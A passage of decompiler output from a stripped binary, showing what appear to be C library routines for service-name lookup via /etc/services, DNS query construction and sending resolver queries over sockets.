                uVar22 = (uint)(char)local_148[0];
                if ((4 < uVar22 - 9) &&
                   (pbVar16 = pbVar18, uVar12 = (uint)local_148[0], local_148[0] != 0x20))
                goto LAB_004068f3;
LAB_004068c0:
                do {
                  do {
                    bVar2 = pbVar18[1];
                    uVar22 = (uint)(char)bVar2;
                    pbVar18 = pbVar18 + 1;
                  } while (uVar22 - 9 < 5);
                } while (bVar2 == 0x20);
                pbVar16 = pbVar18;
                uVar12 = uVar22;
                if (bVar2 != 0) {
LAB_004068f3:
                  do {
                    if ((4 < uVar22 - 9) && ((char)uVar12 != ' ')) {
                      bVar2 = pbVar18[1];
                      pbVar18 = pbVar18 + 1;
                      if (bVar2 != 0) {
                        uVar22 = (uint)(char)bVar2;
                        uVar12 = (uint)bVar2;
                        goto LAB_004068f3;
                      }
                    }
                    if (pbVar16 == pbVar18) break;
                    uVar21 = (long)pbVar18 - (long)pbVar16;
                    if (uVar21 < 0xff - uVar11) {
                      FUN_0040e220(param_2 + uVar11 + 1,pbVar16,uVar21);
                      param_2[uVar11 + 1 + uVar21] = 0;
                      uVar21 = FUN_00405750(param_1,param_2,param_2,param_4,&local_1b8);
                      if ((int)uVar21 != 0) {
                        uVar11 = uVar21 & 0xffffffff;
                        if (0 < (int)uVar21) goto LAB_00406102;
                        goto LAB_004060b0;
                      }
                    }
                    bVar2 = *pbVar18;
                    uVar12 = (uint)bVar2;
                    if (bVar2 == 0) break;
                    uVar22 = (uint)(char)bVar2;
                    if ((uVar22 - 9 < 5) || (pbVar16 = pbVar18, bVar2 == 0x20)) goto LAB_004068c0;
                  } while( true );
                }
              }
              param_2[uVar11] = 0;
              uVar21 = FUN_00405750(param_1,param_2,param_3,param_4,&local_1b8);
              uVar11 = uVar21 & 0xffffffff;
              if (0 < (int)uVar21) goto LAB_00406102;
              if ((int)uVar21 != 0) goto LAB_004060b0;
            }
          }
        }
      }
    }
    uVar11 = 0xfffffffe;
  }
LAB_004060b0:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar11 & 0xffffffff;
  }
  FUN_004027a0();
code_r0x004066c5:
  iVar9 = iVar9 + 1;
  pauVar13 = (undefined1 (*) [16])(pauVar13[1] + 0xc);
  if (iVar9 == iVar5) goto LAB_00406610;
  goto LAB_004066c0;
}

// ---- FUN_00406ab0 @ 00406ab0 ----

int FUN_00406ab0(undefined4 *param_1,char *param_2,int param_3,int param_4,uint param_5)

{
  char *pcVar1;
  char cVar2;
  undefined2 uVar3;
  int iVar4;
  ulong uVar5;
  long lVar6;
  long lVar7;
  long lVar8;
  undefined2 *puVar9;
  char *pcVar10;
  uint *puVar11;
  int iVar12;
  long in_FS_OFFSET;
  int local_5d4;
  char *local_5c0;
  undefined1 local_5b8 [240];
  char local_4c8;
  char local_4c7 [127];
  undefined1 local_448 [1032];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_5c0 = "";
  if (param_4 == 1) {
    if ((param_3 == 0) || (param_3 == 6)) {
      local_5d4 = 6;
      if (param_2 != (char *)0x0) goto LAB_00406b69;
      *param_1 = 0x1060000;
LAB_00406b26:
      iVar12 = 1;
      goto LAB_00406b30;
    }
  }
  else if (param_4 == 2) {
    if ((param_3 == 0) || (param_3 == 0x11)) {
      local_5d4 = 0x11;
      if (param_2 != (char *)0x0) goto LAB_00406b69;
      iVar12 = 1;
      uVar3 = 0;
LAB_00406bda:
      *(undefined2 *)param_1 = uVar3;
      *(undefined2 *)((long)param_1 + 2) = 0x211;
      goto LAB_00406b30;
    }
  }
  else if (param_4 == 0) {
    local_5d4 = param_3;
    if (param_2 == (char *)0x0) {
      uVar5 = 0;
LAB_00406baa:
      uVar3 = (undefined2)uVar5;
      if (local_5d4 == 0x11) {
        iVar12 = 1;
      }
      else {
        *(undefined2 *)param_1 = uVar3;
        *(undefined2 *)((long)param_1 + 2) = 0x106;
        if (local_5d4 == 6) goto LAB_00406b26;
        param_1 = param_1 + 1;
        iVar12 = 2;
      }
      goto LAB_00406bda;
    }
LAB_00406b69:
    if (*param_2 != '\0') {
      uVar5 = FUN_0040cfb0(param_2,&local_5c0,10);
      if (*local_5c0 == '\0') {
        if (uVar5 < 0x10000) goto LAB_00406baa;
      }
      else {
        if ((param_5 & 0x400) != 0) {
          iVar12 = -2;
          goto LAB_00406b30;
        }
        lVar6 = FUN_0040da80(param_2);
        lVar7 = FUN_00409200("/etc/services",local_5b8,local_448,0x408);
        if (lVar7 != 0) {
          iVar12 = 0;
LAB_00406c60:
LAB_00406c68:
          do {
            lVar8 = FUN_00409420(&local_4c8,0x80,lVar7);
            if ((lVar8 == 0) || (1 < iVar12)) {
              FUN_004091f0(lVar7);
              if (0 < iVar12) goto LAB_00406b30;
              goto LAB_00406e0d;
            }
            puVar9 = (undefined2 *)FUN_0040d820(&local_4c8,0x23);
            if (puVar9 != (undefined2 *)0x0) {
              *puVar9 = DAT_00413f26;
            }
            pcVar10 = (char *)FUN_0040e0c0(&local_4c8,param_2);
            if (pcVar10 != (char *)0x0) {
              if (pcVar10 <= &local_4c8) goto LAB_00406ce8;
              do {
                if ((int)pcVar10[-1] - 9U < 5) goto LAB_00406ce8;
                if (pcVar10[-1] == ' ') goto LAB_00406ce8;
                while( true ) {
                  pcVar10 = (char *)FUN_0040e0c0(pcVar10 + 1,param_2);
                  if (pcVar10 == (char *)0x0) goto LAB_00406c68;
                  if (&local_4c8 < pcVar10) break;
LAB_00406ce8:
                  pcVar1 = &local_4c8;
                  cVar2 = local_4c8;
                  if ((((int)pcVar10[lVar6] & 0xdfU) == 0) || ((int)pcVar10[lVar6] - 9U < 5))
                  goto joined_r0x00406d0c;
                }
              } while( true );
            }
          } while( true );
        }
        puVar11 = (uint *)FUN_00402840();
        iVar12 = -0xb;
        if ((0x14 < *puVar11) || ((0x102004UL >> ((ulong)*puVar11 & 0x3f) & 1) == 0))
        goto LAB_00406b30;
      }
    }
  }
  else if (param_2 == (char *)0x0) {
    local_5d4._0_1_ = (undefined1)param_3;
    *(char *)((long)param_1 + 3) = (char)param_4;
    *(undefined2 *)param_1 = 0;
    *(undefined1 *)((long)param_1 + 2) = (undefined1)local_5d4;
    goto LAB_00406b26;
  }
LAB_00406e0d:
  iVar12 = -8;
LAB_00406b30:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return iVar12;
joined_r0x00406d0c:
  while ((cVar2 != '\0' && ((4 < (int)cVar2 - 9U && (cVar2 != ' '))))) {
    pcVar10 = pcVar1 + 1;
    pcVar1 = pcVar1 + 1;
    cVar2 = *pcVar10;
  }
  uVar5 = FUN_0040cfb0(pcVar1,&local_5c0,10);
  if ((uVar5 < 0x10000) && (local_5c0 != pcVar1)) {
    iVar4 = FUN_0040dbb0(local_5c0,&DAT_004132e6,4);
    uVar3 = DAT_00413f24;
    if (iVar4 == 0) {
      if (local_5d4 == 6) goto LAB_00406c60;
      lVar8 = (long)iVar12;
      iVar12 = iVar12 + 1;
      *(short *)(param_1 + lVar8) = (short)uVar5;
      *(undefined2 *)((long)(param_1 + lVar8) + 2) = uVar3;
    }
    iVar4 = FUN_0040dbb0(local_5c0,&DAT_004132eb,4);
    if ((iVar4 == 0) && (local_5d4 != 0x11)) {
      lVar8 = (long)iVar12;
      iVar12 = iVar12 + 1;
      *(short *)(param_1 + lVar8) = (short)uVar5;
      *(undefined2 *)((long)param_1 + lVar8 * 4 + 2) = 0x106;
    }
  }
  goto LAB_00406c60;
}

// ---- FUN_00406ed0 @ 00406ed0 ----

void FUN_00406ed0(int param_1,undefined8 param_2,undefined8 param_3,int param_4)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_0040e470(0x2d,(long)param_1,param_2,param_3,(long)param_4,0);
  FUN_00402b60(uVar1);
  return;
}

// ---- FUN_00406f20 @ 00406f20 ----

int FUN_00406f20(uint param_1,long param_2,uint param_3,uint param_4)

{
  char cVar1;
  bool bVar2;
  ushort uVar3;
  int iVar4;
  int iVar5;
  ulong uVar6;
  int iVar7;
  char *pcVar8;
  int iVar9;
  ulong uVar10;
  int iVar11;
  long in_FS_OFFSET;
  undefined8 in_stack_00000010;
  int in_stack_00000018;
  undefined1 local_16c;
  undefined1 local_168 [8];
  undefined1 local_160 [8];
  ushort local_158;
  char local_156;
  undefined1 local_155;
  undefined1 local_153;
  char local_14b [2];
  char acStack_149 [265];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar6 = FUN_0040dc20(param_2,0xff);
  uVar10 = uVar6;
  if (uVar6 == 0) {
LAB_00406f9a:
    iVar11 = 0x11;
    bVar2 = false;
LAB_00406fa2:
    if ((((iVar11 <= in_stack_00000018) && (!bVar2)) && ((param_3 | param_4) < 0x100)) &&
       (param_1 < 0x10)) {
      FUN_0040e277(&local_158,0,(long)iVar11);
      local_155 = 0x20;
      local_153 = 1;
      local_156 = (char)param_1 * '\b' + '\x01';
      FUN_0040e220(local_14b,param_2,uVar10);
      iVar9 = 0xd;
      if (local_14b[0] == '\0') {
        iVar5 = 0x10;
        iVar9 = 0xe;
      }
      else {
        do {
          if (local_14b[0] == '.') goto LAB_00407120;
          pcVar8 = (char *)((long)(iVar9 + 1) + (long)&local_158);
          iVar4 = iVar9;
          do {
            iVar5 = iVar4;
            cVar1 = *pcVar8;
            pcVar8 = pcVar8 + 1;
            iVar4 = iVar5 + 1;
            if (cVar1 == '\0') break;
          } while (cVar1 != '.');
          if (0x3e < (iVar4 - iVar9) - 1U) goto LAB_00407120;
          iVar7 = iVar9 + -1;
          cVar1 = (char)iVar9;
          iVar9 = iVar5 + 2;
          *(char *)((long)&local_158 + (long)iVar7) = (char)iVar4 - cVar1;
          local_14b[0] = *(char *)((long)&local_158 + (long)iVar9);
        } while (local_14b[0] != '\0');
        iVar9 = iVar5 + 3;
        iVar5 = iVar5 + 5;
      }
      local_16c = (undefined1)param_3;
      *(char *)((long)&local_158 + (long)iVar9) = (char)param_4;
      *(undefined1 *)((long)&local_158 + (long)iVar5) = local_16c;
      local_160._0_4_ = local_160._2_4_;
      FUN_0040e640(0,local_168);
      uVar3 = SUB42(local_160._0_4_,2) + (short)local_160._0_4_;
      local_158 = uVar3 * 0x100 | uVar3 >> 8;
      FUN_0040e220(in_stack_00000010,&local_158,(long)iVar11);
      goto LAB_00407126;
    }
  }
  else {
    uVar10 = uVar6 - 1;
    if (*(char *)(param_2 + -1 + uVar6) != '.') {
      iVar11 = (int)uVar6 + 0x12;
      bVar2 = 0xfd < uVar6;
      uVar10 = uVar6;
      goto LAB_00406fa2;
    }
    if (uVar10 == 0) {
      uVar10 = 0;
      goto LAB_00406f9a;
    }
    if (*(char *)(param_2 + -2 + uVar6) != '.') {
      iVar11 = (int)uVar10 + 0x12;
      bVar2 = 0xfd < uVar10;
      goto LAB_00406fa2;
    }
  }
LAB_00407120:
  iVar11 = -1;
LAB_00407126:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return iVar11;
}

// ---- FUN_004071c0 @ 004071c0 ----

long FUN_004071c0(void)

{
  int iVar1;
  int *piVar2;
  long in_FS_OFFSET;
  long local_38;
  long local_30;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_0040e640(1,&local_38);
  if (iVar1 < 0) {
    piVar2 = (int *)FUN_00402840();
    if (*piVar2 == 0x26) {
      FUN_0040e640(0,&local_38);
    }
  }
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return local_38 * 1000 + local_30 / 1000000;
  }
  FUN_004027a0();
}

// ---- FUN_00407260 @ 00407260 ----

undefined8
FUN_00407260(int param_1,undefined8 *param_2,int *param_3,long *param_4,ushort **param_5,int param_6
            ,int *param_7)

{
  ushort *puVar1;
  undefined1 auVar2 [12];
  uint *puVar3;
  undefined1 *puVar4;
  undefined2 *puVar5;
  long lVar6;
  undefined2 uVar7;
  int iVar8;
  int iVar9;
  undefined4 uVar10;
  ulong uVar11;
  int *piVar12;
  undefined8 uVar13;
  ushort **ppuVar14;
  undefined2 **ppuVar15;
  uint *puVar16;
  long lVar17;
  ushort uVar18;
  uint uVar19;
  uint uVar20;
  ulong uVar21;
  undefined8 *puVar22;
  undefined4 *puVar23;
  long lVar24;
  undefined1 *puVar25;
  undefined1 *puVar26;
  undefined1 *puVar28;
  undefined1 *puVar29;
  byte bVar30;
  undefined4 uVar31;
  ushort **ppuVar32;
  ushort **ppuVar33;
  uint uVar34;
  undefined4 *puVar35;
  long *plVar36;
  ushort **ppuVar37;
  undefined1 *puVar38;
  ushort *puVar39;
  ushort **ppuVar40;
  long in_FS_OFFSET;
  undefined1 auStack_298 [8];
  ushort *local_290;
  int *local_288;
  int local_27c;
  ushort **local_278;
  undefined2 *local_270;
  undefined2 **local_268;
  ulong local_260;
  undefined1 *local_258;
  int *local_250;
  ulong local_248;
  long local_240;
  long local_238;
  int local_230;
  int local_22c;
  undefined2 **local_228;
  ushort **local_220;
  undefined8 local_218;
  ushort **local_210;
  ushort **local_208;
  undefined8 *local_200;
  int local_1f8;
  uint local_1f4;
  undefined1 *local_1f0;
  ulong local_1e8;
  ushort **local_1e0;
  undefined2 **local_1d8;
  long *local_1d0;
  ushort **local_1c8;
  ushort **local_1c0;
  ushort **local_1b8;
  ulong local_1b0;
  uint local_1a8;
  int local_1a4;
  ulong local_1a0;
  undefined4 local_190;
  undefined4 local_18c;
  undefined1 local_188 [32];
  undefined2 *local_168;
  undefined4 local_160;
  undefined1 local_15c [16];
  undefined1 local_14c [12];
  undefined4 uStack_140;
  undefined4 uStack_13c;
  byte local_138;
  undefined7 uStack_137;
  undefined8 local_128;
  undefined4 uStack_120;
  undefined4 uStack_11c;
  ushort **ppuStack_118;
  undefined4 uStack_110;
  undefined4 uStack_10c;
  undefined8 uStack_108;
  undefined4 uStack_100;
  undefined4 uStack_fc;
  undefined8 local_f8;
  ushort *local_e8;
  ulong local_e0;
  undefined2 local_d8;
  unkbyte10 Stack_d6;
  undefined4 uStack_cc;
  undefined1 auStack_c8 [12];
  ushort *local_b8;
  undefined8 local_b0;
  ushort *local_a8;
  ulong local_a0;
  undefined8 local_98;
  ushort local_42;
  long local_40;
  undefined1 *puVar27;
  
  local_1b8 = (ushort **)&local_98;
  puVar38 = auStack_298;
  puVar25 = auStack_298;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_d8 = 0;
  Stack_d6 = SUB1610((undefined1  [16])0x0,2);
  uStack_cc = 0;
  auStack_c8 = SUB1612((undefined1  [16])0x0,4);
  ppuVar32 = local_1b8;
  for (lVar17 = 10; lVar17 != 0; lVar17 = lVar17 + -1) {
    *ppuVar32 = (ushort *)0x0;
    ppuVar32 = ppuVar32 + 1;
  }
  local_1a0 = (long)(param_1 + 2) * 8;
  *(uint *)ppuVar32 = 0;
  puVar26 = auStack_298;
  while (puVar25 != auStack_298 + -(local_1a0 + 0xf & 0xfffffffffffff000)) {
    puVar38 = puVar26 + -0x1000;
    *(undefined8 *)(puVar26 + -8) = *(undefined8 *)(puVar26 + -8);
    puVar25 = puVar26 + -0x1000;
    puVar26 = puVar26 + -0x1000;
  }
  uVar11 = (ulong)((uint)(local_1a0 + 0xf) & 0xff0);
  lVar17 = -uVar11;
  puVar26 = puVar38 + lVar17;
  local_220 = (ushort **)(puVar38 + lVar17);
  puVar27 = puVar38 + lVar17;
  if (uVar11 != 0) {
    *(undefined8 *)(puVar38 + -8) = *(undefined8 *)(puVar38 + -8);
  }
  local_1c0 = (ushort **)(long)param_1;
  local_238 = (long)local_1c0 * 4;
  uVar11 = local_238 + 0xf;
  puVar4 = puVar38 + lVar17;
  while (puVar27 != puVar38 + (lVar17 - (uVar11 & 0xfffffffffffff000))) {
    puVar26 = puVar4 + -0x1000;
    *(undefined8 *)(puVar4 + -8) = *(undefined8 *)(puVar4 + -8);
    puVar27 = puVar4 + -0x1000;
    puVar4 = puVar4 + -0x1000;
  }
  uVar21 = (ulong)((uint)uVar11 & 0xff0);
  lVar17 = -uVar21;
  puVar38 = puVar26 + lVar17;
  local_1f0 = puVar26 + lVar17;
  puVar28 = puVar26 + lVar17;
  if (uVar21 != 0) {
    *(undefined8 *)(puVar26 + -8) = *(undefined8 *)(puVar26 + -8);
  }
  puVar4 = puVar26 + lVar17;
  while (puVar28 != puVar26 + (lVar17 - (uVar11 & 0xfffffffffffff000))) {
    puVar38 = puVar4 + -0x1000;
    *(undefined8 *)(puVar4 + -8) = *(undefined8 *)(puVar4 + -8);
    puVar28 = puVar4 + -0x1000;
    puVar4 = puVar4 + -0x1000;
  }
  uVar11 = (ulong)((uint)uVar11 & 0xff0);
  lVar17 = -uVar11;
  puVar26 = puVar38 + lVar17;
  local_288 = (int *)(puVar38 + lVar17);
  puVar29 = puVar38 + lVar17;
  if (uVar11 != 0) {
    *(undefined8 *)(puVar38 + -8) = *(undefined8 *)(puVar38 + -8);
  }
  uVar11 = (long)local_1c0 * 2 + 0xf;
  puVar4 = puVar38 + lVar17;
  while (puVar29 != puVar38 + (lVar17 - (uVar11 & 0xfffffffffffff000))) {
    puVar26 = puVar4 + -0x1000;
    *(undefined8 *)(puVar4 + -8) = *(undefined8 *)(puVar4 + -8);
    puVar29 = puVar4 + -0x1000;
    puVar4 = puVar4 + -0x1000;
  }
  uVar11 = (ulong)((uint)uVar11 & 0xff0);
  lVar17 = -uVar11;
  local_290 = (ushort *)(puVar26 + lVar17);
  if (uVar11 != 0) {
    *(undefined8 *)(puVar26 + -8) = *(undefined8 *)(puVar26 + -8);
  }
  *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407441;
  local_250 = param_3;
  local_208 = param_5;
  local_200 = param_2;
  local_1f8 = param_6;
  local_1d0 = param_4;
  local_1a4 = param_1;
  FUN_0040e5c0(1,&local_190);
  local_1a8 = local_1a4;
  local_1c8 = (ushort **)CONCAT44(local_1c8._4_4_,param_7[0x18]);
  local_1d8 = (undefined2 **)CONCAT44(local_1d8._4_4_,param_7[0x16]);
  if (param_7[0x15] == 0) {
    local_1b0 = CONCAT44(local_1b0._4_4_,local_1a4);
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40760a;
    local_1a8 = FUN_00408d00(2,0x80802,0);
    local_1f4 = 0;
    local_1a4 = 0x10;
    local_22c = 2;
LAB_00407635:
    uVar31 = (int)local_1b0;
LAB_0040763c:
    local_d8 = (undefined2)local_22c;
    if (-1 < (int)local_1a8) {
LAB_00407651:
      local_270 = &local_d8;
      local_1b0 = CONCAT44(local_1b0._4_4_,uVar31);
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40767a;
      iVar8 = FUN_00410150(local_1a8,local_270,local_1a4);
      if (-1 < iVar8) {
        iVar8 = (int)local_1c8 * 1000;
        ppuVar32 = (ushort **)((long)local_220 + (local_1a0 - 0x10));
        if (0 < (int)local_1b0) {
          ppuVar14 = local_220;
          if (((int)ppuVar32 - (int)local_220 & 8U) != 0) {
            *(uint *)local_220 = 0xffffffff;
            ppuVar14 = local_220 + 1;
            if (ppuVar14 == ppuVar32) goto LAB_004076f6;
          }
          do {
            *(uint *)ppuVar14 = 0xffffffff;
            ppuVar40 = ppuVar14 + 2;
            *(uint *)(ppuVar14 + 1) = 0xffffffff;
            ppuVar14 = ppuVar40;
          } while (ppuVar40 != ppuVar32);
        }
LAB_004076f6:
        local_1a0 = CONCAT44(local_1a0._4_4_,(int)local_1b0);
        local_278 = local_220 + (long)local_1c0;
        *(undefined2 *)((long)local_278 + 4) = 1;
        *(uint *)local_278 = local_1a8;
        *(uint *)(local_278 + 1) = 0xfffffffe;
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407746;
        FUN_0040e4e0(local_188,&LAB_00407180);
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407753;
        FUN_0040e5c0(local_190,0);
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407768;
        FUN_0040e277(local_208,0,local_238);
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40776f;
        ppuVar15 = (undefined2 **)FUN_004071c0();
        uVar19 = (uint)local_1a0;
        puVar38 = local_188;
        if (iVar8 != 0) {
          iVar9 = (uint)local_1a0 + 1;
          local_1a0 = local_1a0 & 0xffffffff00000000;
          local_240 = (long)iVar9;
          local_230 = iVar8 / (int)(uint)local_1d8;
          local_1b0 = (ulong)local_1f8;
          local_248 = (ulong)local_230;
          local_228 = (undefined2 **)((long)ppuVar15 - local_248);
          local_260 = (ulong)iVar8;
          local_268 = ppuVar15;
          local_258 = local_188;
LAB_004077ee:
          if ((int)uVar19 < 1) goto LAB_0040842d;
          do {
            uVar20 = 0;
            ppuVar32 = local_208;
            while (0 < (int)*(uint *)ppuVar32) {
              uVar20 = uVar20 + 1;
              ppuVar32 = (ushort **)((long)ppuVar32 + 4);
              if (uVar19 == uVar20) goto LAB_004078d0;
            }
            if (uVar19 == uVar20) {
LAB_004078d0:
              *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4078e4;
              FUN_0040e4f0(local_258,1);
              goto LAB_004078e4;
            }
            if (local_248 <= (ulong)((long)ppuVar15 - (long)local_228)) {
              local_1e0 = (ushort **)CONCAT44(local_1e0._4_4_,uVar19);
              local_1c8 = (ushort **)((long)local_1b8 + (long)(int)local_1f4 * 0x1c);
              ppuVar32 = (ushort **)((long)local_208 + local_238);
              ppuVar14 = local_208;
              puVar22 = local_200;
              piVar12 = local_250;
              local_1d8 = ppuVar15;
              do {
                ppuVar40 = local_1c8;
                if ((*(uint *)ppuVar14 == 0) && (ppuVar33 = local_1b8, local_1f4 != 0)) {
                  do {
                    local_1c0 = ppuVar14;
                    iVar8 = *piVar12;
                    uVar13 = *puVar22;
                    ppuVar37 = (ushort **)((long)ppuVar33 + 0x1c);
                    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x408281;
                    FUN_00408c90(local_1a8,uVar13,(long)iVar8,0x4000,ppuVar33,local_1a4);
                    ppuVar14 = local_1c0;
                    ppuVar33 = ppuVar37;
                  } while (ppuVar37 != ppuVar40);
                }
                ppuVar14 = (ushort **)((long)ppuVar14 + 4);
                piVar12 = piVar12 + 1;
                puVar22 = puVar22 + 1;
              } while (ppuVar14 != ppuVar32);
              ppuVar15 = local_1d8;
              uVar19 = (uint)local_1e0;
              goto LAB_0040829d;
            }
LAB_00407858:
            *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407879;
            iVar8 = FUN_00409110(local_220,local_240,(local_230 - (int)ppuVar15) + (int)local_228);
            puVar5 = local_270;
            if (iVar8 < 1) {
              *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407888;
              ppuVar15 = (undefined2 **)FUN_004071c0();
              puVar38 = local_258;
              if ((ulong)((long)ppuVar15 - (long)local_268) < local_260) goto LAB_004077ee;
              break;
            }
            if ((int)(uint)local_1a0 < (int)uVar19) {
              local_1e0 = &local_e8;
              local_1d8 = &local_168;
LAB_00407965:
              iVar8 = local_1a4;
              local_1e8 = (ulong)(int)(uint)local_1a0;
              local_1c8 = (ushort **)(local_1e8 * 8);
              local_1c0 = (ushort **)(local_1d0 + local_1e8);
              local_e8 = *local_1c0;
              local_14c = SUB1612((undefined1  [16])0x0,0);
              local_168 = puVar5;
              local_160 = local_1a4;
              local_e0 = local_1b0;
              auVar2._8_4_ = 0;
              auVar2._0_8_ = local_1e0;
              local_15c._0_12_ = auVar2 << 0x20;
              local_15c._12_4_ = 1;
              uStack_140 = 0;
              uStack_13c = 0;
              local_138 = 0;
              uStack_137 = 0;
              *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407a02;
              uVar13 = FUN_004106c0(local_1a8,local_1d8,0);
              ppuVar32 = local_1c0;
              uVar20 = local_1f4;
              if (-1 < (int)uVar13) {
                if ((3 < (int)uVar13) && (local_1f4 != 0)) {
                  local_1c0 = (ushort **)CONCAT44(local_1c0._4_4_,uVar19);
                  uVar34 = 0;
                  local_210 = ppuVar32;
                  ppuVar32 = local_1b8;
                  local_218 = uVar13;
                  do {
                    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407a77;
                    iVar9 = FUN_0040d1c0(ppuVar32,puVar5,iVar8);
                    uVar19 = (uint)local_1c0;
                    if (iVar9 == 0) {
                      if (local_1f4 != uVar34) {
                        uVar20 = (uint)local_1a0;
                        if ((int)(uint)local_1c0 <= (int)(uint)local_1a0) goto LAB_00407b02;
                        puVar22 = (undefined8 *)((long)local_1c8 + (long)local_200);
                        goto LAB_00407af0;
                      }
                      break;
                    }
                    uVar34 = uVar34 + 1;
                    ppuVar32 = (ushort **)((long)ppuVar32 + 0x1c);
                  } while (uVar34 != uVar20);
                }
                goto LAB_00407958;
              }
            }
LAB_00407e40:
            ppuVar32 = local_220;
            lVar6 = local_238;
            piVar12 = local_250;
            lVar24 = 0;
            if ((int)uVar19 < 1) {
              *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40852c;
              ppuVar15 = (undefined2 **)FUN_004071c0();
              if (local_260 <= (ulong)((long)ppuVar15 - (long)local_268)) {
LAB_00408543:
                *(undefined8 *)(puVar26 + lVar17 + -8) = 0x408554;
                FUN_0040e4f0(local_258,1);
                uVar13 = 0;
                goto LAB_004075d0;
              }
LAB_0040842d:
              if (uVar19 == 0) goto LAB_00408543;
              if (local_248 <= (ulong)((long)ppuVar15 - (long)local_228)) {
LAB_0040829d:
                local_27c = uVar19 * 2;
                local_228 = ppuVar15;
              }
              goto LAB_00407858;
            }
            local_1c0 = (ushort **)CONCAT44(local_1c0._4_4_,uVar19);
            do {
              while ((*(byte *)((long)ppuVar32 + lVar24 * 2 + 6) & 4) == 0) {
LAB_00407e80:
                lVar24 = lVar24 + 4;
                if (lVar6 == lVar24) goto LAB_00407fc0;
              }
              iVar8 = *(int *)((long)piVar12 + lVar24);
              local_f8 = 0;
              uStack_10c = 0;
              local_128._0_4_ = 0;
              local_128._4_4_ = 0;
              uStack_120 = 0;
              uStack_11c = 0;
              uVar18 = (ushort)iVar8;
              local_42 = uVar18 << 8 | uVar18 >> 8;
              uStack_108 = 0;
              uStack_100 = 0;
              uStack_fc = 0;
              local_b8 = &local_42;
              local_a8 = *(ushort **)((long)local_200 + lVar24 * 2);
              local_b0 = 2;
              local_a0 = (ulong)iVar8;
              ppuStack_118 = &local_b8;
              uStack_110 = 2;
              iVar8 = *(int *)(local_1f0 + lVar24);
              uVar11 = (ulong)iVar8;
              if (uVar11 < 2) {
LAB_0040818c:
                *ppuStack_118 = (ushort *)((long)*ppuStack_118 + uVar11);
                ppuStack_118[1] = (ushort *)((long)ppuStack_118[1] - uVar11);
              }
              else {
                ppuStack_118 = &local_a8;
                uVar11 = uVar11 - 2;
                uStack_110 = 1;
                if (uVar11 < local_a0) goto LAB_0040818c;
                uStack_110 = 0;
                ppuStack_118 = local_1b8;
              }
              uVar31 = *(undefined4 *)((long)ppuVar32 + lVar24 * 2);
              *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407f7c;
              iVar9 = FUN_00408b00(uVar31,&local_128,0x4000);
              if (iVar9 < 0) goto LAB_004078d0;
              iVar8 = iVar8 + iVar9;
              *(int *)(local_1f0 + lVar24) = iVar8;
              if (iVar8 != *(int *)((long)piVar12 + lVar24) + 2) goto LAB_00407e80;
              *(undefined2 *)((long)ppuVar32 + lVar24 * 2 + 4) = 1;
              lVar24 = lVar24 + 4;
            } while (lVar6 != lVar24);
LAB_00407fc0:
            local_1d8 = (undefined2 **)CONCAT44(local_1d8._4_4_,(uint)local_1c0);
            ppuVar32 = local_220;
            ppuVar14 = local_278;
            plVar36 = local_1d0;
            puVar39 = local_290;
            piVar12 = local_288;
            ppuVar40 = local_208;
            do {
              if (((ulong)*ppuVar32 & 0x1000000000000) != 0) {
                local_a8 = (ushort *)*plVar36;
                local_f8 = 0;
                uStack_10c = 0;
                ppuStack_118 = &local_b8;
                iVar8 = *piVar12;
                uVar11 = (ulong)iVar8;
                local_b0 = 2;
                local_a0 = local_1b0;
                uStack_110 = 2;
                local_128._0_4_ = 0;
                local_128._4_4_ = 0;
                uStack_120 = 0;
                uStack_11c = 0;
                uStack_108 = 0;
                uStack_100 = 0;
                uStack_fc = 0;
                local_b8 = puVar39;
                if (uVar11 < 2) {
LAB_004081b0:
                  *ppuStack_118 = (ushort *)((long)*ppuStack_118 + uVar11);
                  ppuStack_118[1] = (ushort *)((long)ppuStack_118[1] - uVar11);
                }
                else {
                  ppuStack_118 = &local_a8;
                  uVar11 = uVar11 - 2;
                  uStack_110 = 1;
                  if (uVar11 < local_1b0) goto LAB_004081b0;
                  uStack_110 = 0;
                  ppuStack_118 = local_1b8;
                }
                uVar19 = *(uint *)ppuVar32;
                local_1c0 = (ushort **)CONCAT44(local_1c0._4_4_,iVar8);
                *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4080f4;
                local_1c8 = ppuVar14;
                iVar8 = FUN_004106c0(uVar19,&local_128,0);
                puVar3 = (uint *)CONCAT44(local_128._4_4_,(undefined4)local_128);
                local_128 = puVar3;
                if (iVar8 < 1) goto LAB_004078d0;
                iVar8 = iVar8 + (uint)local_1c0;
                *piVar12 = iVar8;
                ppuVar14 = local_1c8;
                local_128 = (uint *)CONCAT44(local_128._4_4_,(undefined4)local_128);
                if (1 < iVar8) {
                  uVar19 = (uint)(byte)*puVar39 * 0x100 + (uint)*(byte *)((long)puVar39 + 1);
                  local_128 = puVar3;
                  if (uVar19 < 0xd) goto LAB_004078d0;
                  if (((int)(uVar19 + 1) < iVar8) ||
                     (local_128 = (uint *)CONCAT44(local_128._4_4_,(undefined4)local_128),
                     local_1f8 + 1 < iVar8)) {
                    local_128 = puVar3;
